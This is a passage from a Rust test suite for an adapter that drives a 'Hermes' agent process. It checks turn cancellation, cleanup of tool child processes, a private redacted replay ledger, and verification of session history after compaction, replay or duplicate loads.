        false,
    );
    let adapter = launch(&fixture, "cancel-tool", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "run the sleep tool"))
        .await
        .unwrap();
    let events = collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::ToolInputStarted { .. }),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let started = events
        .iter()
        .find_map(|event| match event {
            AdapterEvent::ToolInputStarted {
                tool_call_id, name, ..
            } => Some((tool_call_id.clone(), name.clone())),
            _ => None,
        })
        .expect("ToolInputStarted");
    // Public ids/names are opaque; the native tool id and raw title never
    // cross into events.
    assert!(started.0.starts_with("hermes-tool-"));
    assert!(!started.0.contains("native-tool-cancel"));
    assert_eq!(started.1, "execute");
    let child_pids: Vec<u32> = wait_for_file(&fixture.pids_path, Duration::from_secs(5))
        .await
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|pid| pid.as_u64())
        .map(|pid| pid as u32)
        .collect();
    assert_eq!(child_pids.len(), 1);
    assert!(pid_alive(child_pids[0]));
    let handle = turn.turn_handle().clone();
    // Unknown handle → not active; foreign session → not owned.
    assert!(
        !adapter
            .interrupt(&session_id, &NativeTurnHandle::new("hermes-turn-unknown"))
            .await
            .unwrap()
    );
    assert!(matches!(
        adapter.interrupt("other-session", &handle).await,
        Err(AdapterError::SessionNotOwned(_))
    ));
    assert!(adapter.interrupt(&session_id, &handle).await.unwrap());
    // A repeated stop is still accepted but never sends a second cancel.
    assert!(adapter.interrupt(&session_id, &handle).await.unwrap());
    let rest = collect_rest(&mut turn).await.unwrap();
    assert!(rest.iter().any(|event| matches!(
        event,
        AdapterEvent::ToolFailed { tool_call_id, .. } if tool_call_id == &started.0
    )));
    assert!(rest.iter().any(|event| matches!(
        event,
        AdapterEvent::ExecutionInterrupted { reason, .. } if reason == "user"
    )));
    assert!(matches!(
        turn.terminal(),
        Some(TurnStatus::Interrupted { reason }) if reason == "user"
    ));
    assert!(
        !rest
            .iter()
            .any(|event| matches!(event, AdapterEvent::ExecutionSucceeded { .. })),
        "a cancelled turn is never reported as succeeded"
    );
    let log = read_log(&fixture.log_path);
    assert_eq!(notifications(&log, "session/cancel").len(), 1);
    assert_eq!(
        log.iter()
            .filter(|entry| entry["event"] == json!("cancel_received"))
            .count(),
        1
    );
    // The tool child is gone and the session survives for the next turn.
    assert!(wait_pid_dead(child_pids[0], Duration::from_secs(3)).await);
    // Persisted first, redacted, private: the ledger proves the cancellation
    // without storing the user text, native ids or the session id.
    let home = find_hermes_home(&fixture.root);
    let ledger_path = home
        .parent()
        .unwrap()
        .parent()
        .unwrap()
        .join(REPLAY_LEDGER_FILE);
    use std::os::unix::fs::MetadataExt;
    assert_eq!(
        std::fs::metadata(&ledger_path).unwrap().mode() & 0o777,
        0o600
    );
    let ledger_text = std::fs::read_to_string(&ledger_path).unwrap();
    assert!(!ledger_text.contains("run the sleep tool"));
    assert!(!ledger_text.contains("native-tool-cancel"));
    assert!(!ledger_text.contains(&session_id));
    assert!(ledger_text.contains(&format!("\"turn\":\"{}\"", handle.as_str())));
    let summary = adapter.replay_ledger_summary().await;
    assert_eq!(summary.cancelled, 1);
    assert_eq!(summary.projected, 1);
    let mut next = adapter
        .open_turn(&session_id, turn_request(&fixture, "thanks"))
        .await
        .unwrap();
    let events = collect_rest(&mut next).await.unwrap();
    assert!(
        events
            .iter()
            .any(|event| matches!(event, AdapterEvent::ExecutionSucceeded { .. }))
    );
    assert!(
        !adapter.interrupt(&session_id, &handle).await.unwrap(),
        "a finished turn is no longer active"
    );
    adapter.shutdown().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn hermes_cancel_cleans_orphaned_stubborn_tool_child_with_sigkill() {
    // Hermes did not reap the tool child and it ignores SIGTERM: the bounded
    // cleanup escalates to SIGKILL and the turn still ends `Interrupted`
    // because nothing is left behind.
    let fixture = make_fixture(
        &json!({"prompt": {"behavior": "tool_wait_cancel", "tool": {
            "id": "native-tool-stubborn", "spawn": "sleep 120", "ignore_sigterm": true, "kill_on_cancel": false
        }}}),
        false,
    );
    let adapter = launch(&fixture, "cancel-stubborn", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "run the stubborn tool"))
        .await
        .unwrap();
    collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::ToolInputStarted { .. }),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let child_pid = wait_for_file(&fixture.pids_path, Duration::from_secs(5)).await[0]
        .as_u64()
        .unwrap() as u32;
    assert!(pid_alive(child_pid));
    let handle = turn.turn_handle().clone();
    assert!(adapter.interrupt(&session_id, &handle).await.unwrap());
    let started = Instant::now();
    collect_rest(&mut turn).await.unwrap();
    assert!(
        started.elapsed() < Duration::from_secs(10),
        "bounded cleanup"
    );
    assert!(matches!(
        turn.terminal(),
        Some(TurnStatus::Interrupted { reason }) if reason == "user"
    ));
    assert!(wait_pid_dead(child_pid, Duration::from_secs(1)).await);
    assert_eq!(adapter.last_diagnostic().await, None);
    let home = find_hermes_home(&fixture.root);
    assert!(
        find_hermes_home_processes(&home)
            .iter()
            .all(|pid| pid_alive(*pid))
    );
    adapter.shutdown().await;
    assert!(find_hermes_home_processes(&home).is_empty());
}

// ---- cancelled-turn replay (R1) -------------------------------------------------------------

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn hermes_cancelled_turn_partial_replay_is_deduped_or_needs_verification() {
    let fixture = make_fixture(
        &json!({
            "prompt_scripts": [
                {"behavior": "tool_wait_cancel", "tool": {"id": "native-tool-cancel", "spawn": "sleep 120", "kill_on_cancel": true}},
                {"behavior": "text"}
            ],
            "load": {"replay_from_cancelled_turn": true, "replay_variant": "ok"}
        }),
        false,
    );
    let adapter = launch(&fixture, "cancel-replay", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(
            &session_id,
            turn_request(&fixture, "run the sleep tool then stop"),
        )
        .await
        .unwrap();
    collect_until(
        &mut turn,
        |event| matches!(event, AdapterEvent::ToolInputStarted { .. }),
        Duration::from_secs(20),
    )
    .await
    .unwrap_or_else(|error| panic!("{error}"));
    let handle = turn.turn_handle().clone();
    assert!(adapter.interrupt(&session_id, &handle).await.unwrap());
    collect_rest(&mut turn).await.unwrap();
    let prompts_before = method_count(&read_log(&fixture.log_path), "session/prompt");

    // The persisted load replays user + tool_call + tool_call_update(failed).
    // The live turn already projected `ToolFailed` + cancelled terminal, so
    // recovery skips the turn: same terminal, no second tool projection, no
    // new prompt and no duplicate load (the retained replay is reused).
    let caps = adapter
        .adopt_session(adopt_request(&fixture, &session_id, None))
        .await
        .unwrap_or_else(|error| panic!("{error}"))
        .expect("adopt confirms capabilities");
    assert!(caps.supports_history_replay);
    let log = read_log(&fixture.log_path);
    assert_eq!(method_count(&log, "session/load"), 1);
    // B5: a turn that was already projected is not recoverable again — the
    // adapter returns an error the upper layer maps to `history_incomplete`
    // without writing events, never a second `Interrupted` terminal.
    let error = adapter
        .recover_turn(&session_id, &handle)
        .await
        .expect_err("already projected live");
    assert!(matches!(error, AdapterError::Unsupported(_)), "{error}");
    assert!(
        error
            .to_string()
            .contains("cancelled_turn_already_projected")
    );
    assert_eq!(
        adapter.last_diagnostic().await,
        Some("cancelled_turn_already_projected")
    );
    assert!(matches!(
        adapter.recover_turn(&session_id, &handle).await,
        Err(AdapterError::Unsupported(_))
    ));
    let log = read_log(&fixture.log_path);
    assert_eq!(method_count(&log, "session/prompt"), prompts_before);
    assert_eq!(
        method_count(&log, "session/load"),
        1,
        "retained replay is reused"
    );
    let summary = adapter.replay_ledger_summary().await;
    assert_eq!(summary.projected, 1);
    adapter.shutdown().await;

    // Crash before the live projection: the persisted record is still
    // unprojected, so a fresh adapter generation projects the cancelled turn
    // exactly once (`ToolFailed` + cancelled terminal) from the replay, then
    // marks it projected. Nothing is re-prompted.
    let home = find_hermes_home(&fixture.root);
    let ledger_path = home
        .parent()
        .unwrap()
        .parent()
        .unwrap()
        .join(REPLAY_LEDGER_FILE);
    let mut ledger: Value =
        serde_json::from_str(&std::fs::read_to_string(&ledger_path).unwrap()).unwrap();
    for record in ledger["cancelled"].as_array_mut().unwrap() {
        record["projected"] = json!(false);
    }
    std::fs::write(&ledger_path, serde_json::to_vec(&ledger).unwrap()).unwrap();
    write_scenario(
        &fixture,
        &json!({
            "prompt_scripts": [{"behavior": "text"}],
            "list_sessions": [{"sessionId": session_id, "cwd": fixture.workspace.to_string_lossy().into_owned()}],
            "load": {"replay": cancelled_replay("ok", "run the sleep tool then stop")}
        }),
    );
    let adapter = launch(&fixture, "cancel-replay", launch_options(None, None))
        .await
        .unwrap();
    adapter
        .adopt_session(adopt_request(&fixture, &session_id, None))
        .await
        .unwrap_or_else(|error| panic!("{error}"));
    // B5: two concurrent recoveries race for the single projection right
    // (persisted claim): exactly one gets the projection, the other is
    // refused as already projected without any event it could write.
    let (first, second) = tokio::join!(
        adapter.recover_turn(&session_id, &handle),
        adapter.recover_turn(&session_id, &handle)
    );
    let recovered = match (first, second) {
        (Ok(recovered), Err(error)) | (Err(error), Ok(recovered)) => {
            assert!(matches!(error, AdapterError::Unsupported(_)), "{error}");
            assert!(
                error
                    .to_string()
                    .contains("cancelled_turn_already_projected")
            );
            recovered
        }
        (first, second) => panic!("exactly one recovery must project: {first:?} / {second:?}"),
    };
    assert_eq!(recovered.inbox_id, handle.as_str());
    assert!(matches!(recovered.status, TurnStatus::Interrupted { reason } if reason == "user"));
    assert_eq!(recovered.tools.len(), 1);
    assert!(matches!(
        recovered.tools[0].state,
        clowder_daemon::opencode::ToolState::Failed
    ));
    assert!(recovered.tools[0].id.starts_with("hermes-tool-"));
    assert!(recovered.final_texts.is_empty());
    assert_eq!(adapter.replay_ledger_summary().await.projected, 1);
    let ledger_text = std::fs::read_to_string(&ledger_path).unwrap();
    assert!(ledger_text.contains("\"projected\":true"));
    assert!(matches!(
        adapter.recover_turn(&session_id, &handle).await,
        Err(AdapterError::Unsupported(_))
    ));
    let log = read_log(&fixture.log_path);
    assert_eq!(
        method_count(&log, "session/prompt"),
        0,
        "recovery never re-sends the prompt"
    );
    assert_eq!(
        method_count(&log, "session/load"),
        1,
        "retained replay is reused"
    );
    adapter.shutdown().await;

    // Deviations on a fresh adapter generation (ledger persists on disk):
    // completed tool, assistant body or a missing counterpart are
    // NeedsVerification(history_incomplete) on the recover path and never
    // re-prompt; a duplicate item fails the load itself.
    for (variant, adopt_fails, diagnostic) in [
        ("completed", false, "cancelled_turn_tool_completed"),
        ("assistant_body", false, "cancelled_turn_assistant_body"),
        ("missing", false, "cancelled_turn_partial_replay_missing"),
        ("duplicate_tool", true, "history_duplicate_item"),
    ] {
        let scenario = json!({
            "prompt_scripts": [{"behavior": "text"}],
            "load": {"replay_from_cancelled_turn": true, "replay_variant": variant}
        });
        // The fresh fake process has no recorded cancelled prompt; seed the
        // replay from the scenario's recorded text instead.
        let mut scenario = scenario;
        scenario["load"]["replay_from_cancelled_turn"] = json!(false);
        scenario["load"]["replay"] = cancelled_replay(variant, "run the sleep tool then stop");
        scenario["list_sessions"] = json!([{
            "sessionId": session_id,
            "cwd": fixture.workspace.to_string_lossy().into_owned()
        }]);
        write_scenario(&fixture, &scenario);
        let adapter = launch(&fixture, "cancel-replay", launch_options(None, None))
            .await
            .unwrap();
        let adopted = adapter
            .adopt_session(adopt_request(&fixture, &session_id, None))
            .await;
        if adopt_fails {
            let error = adopted.expect_err("duplicate items fail the load");
            assert!(matches!(error, AdapterError::Protocol(_)), "{error}");
        } else {
            adopted.unwrap_or_else(|error| panic!("{error}"));
            let error = adapter
                .recover_turn(&session_id, &handle)
                .await
                .expect_err("deviation must need verification");
            assert!(
                matches!(error, AdapterError::Unsupported(_)),
                "got {error:?}"
            );
            assert!(error.to_string().contains(diagnostic), "{error}");
        }
        assert_eq!(adapter.last_diagnostic().await, Some(diagnostic));
        assert!(
            !read_log(&fixture.log_path)
                .iter()
                .any(|entry| entry.get("method") == Some(&json!("session/prompt"))),
            "recovery never re-sends the prompt"
        );
        adapter.shutdown().await;
    }
    // A handle without a persisted cancelled-turn record cannot be verified.
    let mut scenario = json!({"prompt_scripts": [{"behavior": "text"}], "load": {"replay": text_replay("hello-world", "hello-world")}});
    scenario["list_sessions"] = json!([{
        "sessionId": session_id,
        "cwd": fixture.workspace.to_string_lossy().into_owned()
    }]);
    write_scenario(&fixture, &scenario);
    let adapter = launch(&fixture, "cancel-replay", launch_options(None, None))
        .await
        .unwrap();
    adapter
        .adopt_session(adopt_request(&fixture, &session_id, None))
        .await
        .unwrap_or_else(|error| panic!("{error}"));
    let error = adapter
        .recover_turn(&session_id, &NativeTurnHandle::new("hermes-turn-999"))
        .await
        .expect_err("unknown handle");
    assert!(matches!(error, AdapterError::Unsupported(_)));
    assert_eq!(adapter.last_diagnostic().await, Some("history_incomplete"));
    adapter.shutdown().await;
}

/// Fake replay of a cancelled turn (user text, thought chunks, tool_call,
/// failed update) with the probe-observed deviations. Real Hermes 1.0.0
/// replays `agent_thought_chunk` items before the tool call; they must not be
/// mistaken for an assistant body.
fn cancelled_replay(variant: &str, user: &str) -> Value {
    let mut items = vec![
        json!({"sessionUpdate": "user_message_chunk", "content": {"type": "text", "text": user}}),
    ];
    if variant != "no_thoughts" {
        items.push(json!({"sessionUpdate": "agent_thought_chunk", "content": {"type": "text", "text": "I should run"}}));
        items.push(json!({"sessionUpdate": "agent_thought_chunk", "content": {"type": "text", "text": "the sleep tool"}}));
    }
    if variant == "assistant_body" {
        items.push(json!({"sessionUpdate": "agent_message_chunk", "content": {"type": "text", "text": "partial"}}));
    }
    items.push(json!({"sessionUpdate": "tool_call", "toolCallId": "native-tool-cancel", "kind": "execute", "title": "terminal: t"}));
    if variant == "duplicate_tool" {
        items.push(json!({"sessionUpdate": "tool_call", "toolCallId": "native-tool-cancel", "kind": "execute", "title": "terminal: t"}));
    }
    let status = if variant == "completed" {
        "completed"
    } else {
        "failed"
    };
    items.push(json!({"sessionUpdate": "tool_call_update", "toolCallId": "native-tool-cancel", "status": status}));
    if variant == "missing" {
        items[0]["content"]["text"] = json!("a different prompt");
    }
    Value::Array(items)
}

// ---- compaction / load / resume (R3, D7) ----------------------------------------------------

#[tokio::test]
async fn hermes_in_place_compaction_detects_summary_without_depth() {
    // Default in-place compaction: depth stays 0 / kind root, but the live
    // replay lost the archived turn and carries `compactionSummary`.
    let summary_chunk = json!({
        "sessionUpdate": "agent_message_chunk",
        "content": {"type": "text", "text": "[CONTEXT COMPACTION — REFERENCE ONLY] ..."},
        "_meta": {"hermes": {"compactionSummary": true}}
    });
    for chunk in [summary_chunk.clone(), {
        let mut alt = summary_chunk.clone();
        alt.as_object_mut().unwrap().remove("_meta");
        alt["field_meta"] = json!({"hermes": {"compactionSummary": true}});
        alt
    }] {
        let fixture = make_fixture(
            &json!({
                "prompt_scripts": [{"behavior": "text"}],
                "load": {"replay": [text_replay("T1", "T1")[0], text_replay("T1", "T1")[1], chunk]}
            }),
            false,
        );
        let adapter = launch(&fixture, "compaction-in-place", launch_options(None, None))
            .await
            .unwrap();
        let session_id = adapter
            .create_session(create_request(&fixture, None))
            .await
            .unwrap()
            .info
            .id;
        let mut turn = adapter
            .open_turn(&session_id, turn_request(&fixture, "T1"))
            .await
            .unwrap();
        collect_rest(&mut turn).await.unwrap();
        let error = adapter
            .adopt_session(adopt_request(&fixture, &session_id, None))
            .await
            .expect_err("compaction summary must need verification");
        assert!(matches!(error, AdapterError::Protocol(_)), "{error}");
        assert!(
            error
                .to_string()
                .contains("compaction_summary_without_expected_history")
        );
        assert_eq!(
            adapter.last_diagnostic().await,
            Some("compaction_summary_without_expected_history")
        );
        // The binding is untouched: the session keeps its id and can continue;
        // recovery of any earlier turn is refused.
        let mut turn = adapter
            .open_turn(&session_id, turn_request(&fixture, "T2"))
            .await
            .unwrap();
        collect_rest(&mut turn).await.unwrap();
        assert_eq!(
            read_log(&fixture.log_path)
                .iter()
                .rfind(|entry| entry.get("method") == Some(&json!("session/prompt")))
                .unwrap()["params"]["sessionId"],
            json!(session_id)
        );
        adapter.shutdown().await;
    }
    // Control: depth 0, root, no summary → verified.
    let fixture = make_fixture(
        &json!({"prompt_scripts": [{"behavior": "text"}], "load": {"replay": text_replay("T1", "T1")}}),
        false,
    );
    let adapter = launch(&fixture, "compaction-in-place", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "T1"))
        .await
        .unwrap();
    collect_rest(&mut turn).await.unwrap();
    adapter
        .adopt_session(adopt_request(&fixture, &session_id, None))
        .await
        .unwrap_or_else(|error| panic!("{error}"));
    adapter.shutdown().await;
}

#[tokio::test]
async fn hermes_legacy_rotation_provenance_and_tip_alias() {
    // Legacy rotation: depth 1 / continuation with a distinct physical tip.
    // Clowder never rebinds to the tip and never trusts depth alone.
    let fixture = make_fixture(
        &json!({
            "prompt_scripts": [{"behavior": "text"}],
            "load": {"replay": text_replay("T1", "T1"), "provenance": {
                "acpSessionId": "fake-session-1", "currentHermesSessionId": "fake-tip",
                "rootHermesSessionId": "fake-session-1", "parentHermesSessionId": "fake-session-1",
                "sessionKind": "continuation", "compressionDepth": 1
            }}
        }),
        false,
    );
    let adapter = launch(&fixture, "legacy-rotation", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "T1"))
        .await
        .unwrap();
    collect_rest(&mut turn).await.unwrap();
    let error = adapter
        .adopt_session(adopt_request(&fixture, &session_id, None))
        .await
        .expect_err("rotation must need verification");
    assert!(matches!(error, AdapterError::Protocol(_)));
    assert!(
        error
            .to_string()
            .contains("compaction_depth_without_expected_history")
    );
    assert_eq!(
        adapter.last_diagnostic().await,
        Some("compaction_depth_without_expected_history")
    );
    // Ownership is not rewritten: the next turn still uses the logical id.
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "T2"))
        .await
        .unwrap();
    collect_rest(&mut turn).await.unwrap();
    assert_eq!(
        read_log(&fixture.log_path)
            .iter()
            .rfind(|entry| entry.get("method") == Some(&json!("session/prompt")))
            .unwrap()["params"]["sessionId"],
        json!(session_id)
    );
    adapter.shutdown().await;

    // Continuation kind alone (depth 0) is still rotation evidence.
    let fixture = make_fixture(
        &json!({
            "prompt_scripts": [{"behavior": "text"}],
            "load": {"replay": text_replay("T1", "T1"), "provenance": {"sessionKind": "continuation", "compressionDepth": 0}}
        }),
        false,
    );
    let adapter = launch(&fixture, "legacy-rotation", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "T1"))
        .await
        .unwrap();
    collect_rest(&mut turn).await.unwrap();
    let error = adapter
        .adopt_session(adopt_request(&fixture, &session_id, None))
        .await
        .expect_err("continuation must need verification");
    assert!(
        error
            .to_string()
            .contains("compaction_continuation_without_expected_history")
    );
    adapter.shutdown().await;

    // Tip alias: Hermes accepts a load by the physical tip id, but the
    // provenance still reports depth 1 → NeedsVerification; a provenance that
    // names another session than the requested one is a binding change.
    let fixture = make_fixture(&json!({}), false);
    let workspace = fixture.workspace.to_string_lossy().into_owned();
    write_scenario(
        &fixture,
        &json!({
            "list_sessions": [
                {"sessionId": "fake-tip", "cwd": workspace},
                {"sessionId": "fake-session-1", "cwd": workspace}
            ],
            "load": {"replay": text_replay("T1", "T1"), "provenance": {
                "acpSessionId": "fake-tip", "currentHermesSessionId": "fake-tip",
                "sessionKind": "continuation", "compressionDepth": 1
            }}
        }),
    );
    let adapter = launch(&fixture, "legacy-rotation", launch_options(None, None))
        .await
        .unwrap();
    let error = adapter
        .adopt_session(adopt_request(&fixture, "fake-tip", None))
        .await
        .expect_err("tip alias load is still rotation");
    assert!(
        error
            .to_string()
            .contains("compaction_depth_without_expected_history")
    );
    // Non-u64 depth fails closed (kept from #97).
    let fixture = make_fixture(&json!({}), false);
    write_scenario(
        &fixture,
        &json!({
            "list_sessions": [{"sessionId": "fake-session-1", "cwd": fixture.workspace.to_string_lossy().into_owned()}],
            "load": {"replay": text_replay("T1", "T1"), "provenance": {"compressionDepth": "1"}}
        }),
    );
    let adapter = launch(&fixture, "legacy-rotation", launch_options(None, None))
        .await
        .unwrap();
    let error = adapter
        .adopt_session(adopt_request(&fixture, "fake-session-1", None))
        .await
        .expect_err("string depth must fail closed");
    assert!(matches!(error, AdapterError::Protocol(_)));
    adapter.shutdown().await;
}

#[tokio::test]
async fn hermes_zero_replay_load_needs_verification() {
    // Fresh adapter: the persisted session is listed with the right cwd, the
    // load answers ok, but nothing is replayed → NeedsVerification, never a
    // "recovered" session and never a prompt.
    let fixture = make_fixture(&json!({}), false);
    let scenario = json!({
        "list_sessions": [{"sessionId": "fake-session-1", "cwd": fixture.workspace.to_string_lossy().into_owned()}],
        "load": {"replay": []}
    });
    write_scenario(&fixture, &scenario);
    let adapter = launch(&fixture, "zero-replay", launch_options(None, None))
        .await
        .unwrap();
    let error = adapter
        .adopt_session(adopt_request(&fixture, "fake-session-1", None))
        .await
        .expect_err("zero replay must need verification");
    assert!(matches!(error, AdapterError::Protocol(_)));
    assert!(error.to_string().contains("history_zero_replay"));
    assert_eq!(adapter.last_diagnostic().await, Some("history_zero_replay"));
    assert!(matches!(
        adapter
            .recover_turn("fake-session-1", &NativeTurnHandle::new("hermes-turn-1"))
            .await,
        Err(AdapterError::SessionNotOwned(_))
    ));
    assert!(
        !read_log(&fixture.log_path)
            .iter()
            .any(|entry| entry.get("method") == Some(&json!("session/prompt")))
    );
    adapter.shutdown().await;

    // After real turns, a zero replay is still NeedsVerification and the
    // in-flight handle has no persisted counterpart.
    let fixture = make_fixture(
        &json!({"prompt_scripts": [{"behavior": "text"}], "load": {"replay": []}}),
        false,
    );
    let adapter = launch(&fixture, "zero-replay", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "hello"))
        .await
        .unwrap();
    let handle = turn.turn_handle().clone();
    collect_rest(&mut turn).await.unwrap();
    let error = adapter
        .adopt_session(adopt_request(&fixture, &session_id, None))
        .await
        .expect_err("zero replay after turns");
    assert!(error.to_string().contains("history_zero_replay"));
    let error = adapter
        .recover_turn(&session_id, &handle)
        .await
        .expect_err("no persisted counterpart");
    assert!(matches!(error, AdapterError::Unsupported(_)));
    assert_eq!(adapter.last_diagnostic().await, Some("history_incomplete"));
    adapter.shutdown().await;

    // Only config/command notifications (no message chunks) count as zero.
    let fixture = make_fixture(&json!({}), false);
    write_scenario(
        &fixture,
        &json!({
            "list_sessions": [{"sessionId": "fake-session-1", "cwd": fixture.workspace.to_string_lossy().into_owned()}],
            "load": {"replay": [{"sessionUpdate": "config_option_update", "configOptions": []}]}
        }),
    );
    let adapter = launch(&fixture, "zero-replay", launch_options(None, None))
        .await
        .unwrap();
    let error = adapter
        .adopt_session(adopt_request(&fixture, "fake-session-1", None))
        .await
        .expect_err("config-only replay is zero replay");
    assert!(error.to_string().contains("history_zero_replay"));
    adapter.shutdown().await;
}

#[tokio::test]
async fn hermes_duplicate_load_dedupes_or_needs_verification() {
    // (a) Identical repeated loads are idempotent: both verified, the ledger
    // counts both, no turn is re-sent.
    let fixture = make_fixture(
        &json!({"prompt_scripts": [{"behavior": "text"}], "load": {"replay": text_replay("hello-world", "hello-world")}}),
        false,
    );
    let adapter = launch(&fixture, "dup-load", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "hello-world"))
        .await
        .unwrap();
    let handle = turn.turn_handle().clone();
    collect_rest(&mut turn).await.unwrap();
    for _ in 0..2 {
        adapter
            .adopt_session(adopt_request(&fixture, &session_id, None))
            .await
            .unwrap_or_else(|error| panic!("{error}"));
    }
    let log = read_log(&fixture.log_path);
    assert_eq!(method_count(&log, "session/load"), 2);
    assert_eq!(method_count(&log, "session/prompt"), 1);
    assert_eq!(adapter.replay_ledger_summary().await.loads, 2);
    // A completed turn has no cancelled-turn record: recovery is refused, the
    // turn is never re-sent.
    assert!(matches!(
        adapter.recover_turn(&session_id, &handle).await,
        Err(AdapterError::Unsupported(_))
    ));
    adapter.shutdown().await;

    // (b) A changed replay without any turn in between is an inconsistent
    // duplicate load; (c) after a turn the change is expected.
    let fixture = make_fixture(
        &json!({
            "prompt_scripts": [{"behavior": "text"}],
            "load": {"replay_sequence": [
                [text_replay("hello-world", "hello-world")[0], text_replay("hello-world", "hello-world")[1]],
                [text_replay("hello-world", "hello-world")[0], text_replay("hello-world", "hello-world")[1], text_replay("second", "second")[0]]
            ]}
        }),
        false,
    );
    let adapter = launch(&fixture, "dup-load", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "hello-world"))
        .await
        .unwrap();
    collect_rest(&mut turn).await.unwrap();
    adapter
        .adopt_session(adopt_request(&fixture, &session_id, None))
        .await
        .unwrap_or_else(|error| panic!("{error}"));
    let error = adapter
        .adopt_session(adopt_request(&fixture, &session_id, None))
        .await
        .expect_err("changed replay without a turn");
    assert!(error.to_string().contains("history_inconsistent_load"));
    assert_eq!(
        adapter.last_diagnostic().await,
        Some("history_inconsistent_load")
    );
    // B3 regression: the rejected load must not have replaced the verified
    // baseline fingerprint. A third load with the same deviant replay fails
    // again instead of fail-opening as a "same" repeat.
    let error = adapter
        .adopt_session(adopt_request(&fixture, &session_id, None))
        .await
        .expect_err("retry of the deviant replay must fail again");
    assert!(error.to_string().contains("history_inconsistent_load"));
    assert_eq!(
        adapter.last_diagnostic().await,
        Some("history_inconsistent_load")
    );
    assert_eq!(
        adapter.replay_ledger_summary().await.loads,
        1,
        "rejected loads are never committed"
    );
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "second"))
        .await
        .unwrap();
    collect_rest(&mut turn).await.unwrap();
    adapter
        .adopt_session(adopt_request(&fixture, &session_id, None))
        .await
        .unwrap_or_else(|error| panic!("a turn legitimately changes the replay: {error}"));
    adapter.shutdown().await;

    // (e) B3 regression: a brand-new session with zero turns legitimately
    // replays nothing. The first empty `adopt_session` must not be recorded
    // as history, so a second one still verifies; only once a turn happened
    // does an empty replay become `history_zero_replay`.
    let fixture = make_fixture(
        &json!({"prompt_scripts": [{"behavior": "text"}], "load": {"replay_sequence": [[], [], []]}}),
        false,
    );
    let adapter = launch(&fixture, "zero-turn", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    for attempt in 1..=2 {
        adapter
            .adopt_session(adopt_request(&fixture, &session_id, None))
            .await
            .unwrap_or_else(|error| {
                panic!("empty adopt #{attempt} of a zero-turn session: {error}")
            });
        assert_eq!(adapter.last_diagnostic().await, None);
    }
    assert_eq!(adapter.replay_ledger_summary().await.loads, 2);
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "hello"))
        .await
        .unwrap();
    collect_rest(&mut turn).await.unwrap();
    let error = adapter
        .adopt_session(adopt_request(&fixture, &session_id, None))
        .await
        .expect_err("zero replay after a real turn");
    assert!(error.to_string().contains("history_zero_replay"));
    adapter.shutdown().await;

    // (d) Duplicate tool ids inside one replay have no stable dedup key.
    let fixture = make_fixture(&json!({}), false);
    write_scenario(
        &fixture,
        &json!({
            "list_sessions": [{"sessionId": "fake-session-1", "cwd": fixture.workspace.to_string_lossy().into_owned()}],
            "load": {"replay": [
                {"sessionUpdate": "user_message_chunk", "content": {"type": "text", "text": "x"}},
                {"sessionUpdate": "tool_call", "toolCallId": "t1", "kind": "execute"},
                {"sessionUpdate": "tool_call", "toolCallId": "t1", "kind": "execute"}
            ]}
        }),
    );
    let adapter = launch(&fixture, "dup-load", launch_options(None, None))
        .await
        .unwrap();
    let error = adapter
        .adopt_session(adopt_request(&fixture, "fake-session-1", None))
        .await
        .expect_err("duplicate items");
    assert!(error.to_string().contains("history_duplicate_item"));
    assert_eq!(
        adapter.last_diagnostic().await,
        Some("history_duplicate_item")
    );
    adapter.shutdown().await;
}

#[tokio::test]
async fn hermes_cross_cwd_load_and_resume_rejected_before_send() {
    // Local binding: load and resume into another cwd are refused before any
    // wire request; Hermes would otherwise rewrite the session's cwd.
    let fixture = make_fixture(
        &json!({"prompt_scripts": [{"behavior": "text"}], "load": {"replay": text_replay("hello-world", "hello-world")}}),
        false,
    );
    let adapter = launch(&fixture, "cross-cwd", launch_options(None, None))
        .await
        .unwrap();
    let session_id = adapter
        .create_session(create_request(&fixture, None))
        .await
        .unwrap()
        .info
        .id;
    let mut turn = adapter
        .open_turn(&session_id, turn_request(&fixture, "hello-world"))
        .await
        .unwrap();
    collect_rest(&mut turn).await.unwrap();
    assert!(matches!(
        adapter
